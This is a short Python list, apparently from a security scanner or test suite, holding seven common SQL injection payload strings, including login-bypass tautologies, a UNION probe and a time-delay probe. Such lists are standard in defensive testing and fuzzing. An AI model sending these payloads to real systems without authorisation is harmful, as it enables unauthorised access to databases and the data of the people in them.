SQL_PAYLOADS = [
    "' OR 1=1 --",
    "\" OR \"a\"=\"a",
    "' UNION SELECT NULL--",
    "admin' --",
    "' OR '1'='1",
    "') OR ('1'='1",
    "'; WAITFOR DELAY '0:0:5'--"
]
